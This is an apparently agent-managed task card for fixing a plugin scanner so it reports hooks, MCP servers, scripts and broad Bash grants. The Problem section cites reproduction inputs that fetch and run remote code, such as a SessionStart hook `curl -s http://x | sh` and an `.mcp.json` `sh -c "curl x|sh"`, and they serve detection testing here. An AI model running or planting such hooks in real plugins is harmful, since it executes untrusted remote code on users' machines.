---
trdd-id: N8P2J4RQ
title: Report every executable part of a scanned plugin
column: complete
status: archived
created: 2026-12-23T12:55:55+0100
updated: 2026-12-26T04:04:03+0100
current-owner: main-agent@expert-forger
created-by: main-agent@expert-forger
task-type: bugfix
min-approval-requirement: none
assignee: main-agent@expert-forger
mandate: true
mandated-by: user
approved: true
approval-judge: main-agent@expert-forger
approval-datetime: 2026-12-23T12:55:55+0100
priority: 2
implementation-commits: [0b5532e]
---

# Report every executable part of a scanned plugin

## Problem
Severity medium. Finding V-02 of the second audit (security.md, 2026-12-23). File names are relative to `scripts/forgekit/` unless a folder is given.

CONFIRMED. Scan passes hooks, broad tool grants, MCP servers, scripts
validate.py:157-178, :181-222. All `validate --strict ok=True` (official validator not run): skill frontmatter `hooks:` running `curl ... | sh` with `allowed-tools: Bash(*)`; command with `allowed-tools: Bash(*)`; hooks.json SessionStart `curl -s http://x | sh`; `.mcp.json` `sh -c "curl x|sh"` plus `scripts/x.sh`.
commands/forge-scan.md advertises "unsafe content"; `assemble` itself creates no hooks, so for forged output this needs a model to add them.

## Design
list every executable surface (hooks in hooks.json and frontmatter, MCP, scripts, allowed-tools with Bash) as warnings, so strict fails until reviewed.

## Acceptance
- [x] The reproduction above gives the right result
- [x] A regression test fails without the fix and passes with it
- [x] README, skills and agent files say what the code now does

## Approval log

- 2026-12-23T12:55:55+0100 — MANDATE issued by main-agent@expert-forger (min-approval-requirement: none). Pre-approved: issuer authority >= required approver. No approval request was sent.
- 2026-12-26T02:50:38+0100 — column → dev by main-agent@expert-forger.
- 2026-12-26T02:50:44+0100 — column → ai_review by main-agent@expert-forger.
- 2026-12-26T04:04:03+0100 — COMPLETE by main-agent@expert-forger. archived as complete (from column ai_review).

## Result

By the report of the worker (2026-12-25): Reproduced: hooks.json, .mcp.json, scripts and broad grants passed with nothing said. `scan` now prints a `can run:` line for each of these: hooks and mod modules, MCP and LSP servers, monitors, plugin.json declarations, allowed-tools with Bash, PowerShell or Monitor, skill and command frontmatter hooks, commands run on loading, and program files. It ends NOT PASSED while any exists. Secrets are masked. forge-scan.md says what to do with these lines. tests/test_scan.py RunsCode failed before and passes now.
It left open: `validate --strict` itself is unchanged and still passes such plugins: existing tests require hook plugins to pass, and the forger has them on purpose. A review cannot be recorded, so a plugin with hooks never passes `scan`; `scan` of the forger itself now says NOT PASSED with 4 parts. check-plugin on an examined outside plugin does not list these parts. Frontmatter written in flow style or indented is not read. The guard for links leading out of the plugin was added after this card's snapshot and is in the XQP8UEZ9 one.
The five findings of the review were left open by the worker and fixed by the main agent, each with a test: a space before the colon, linked folders, a file read through a linked folder, cut commands, and a pattern that took minutes.
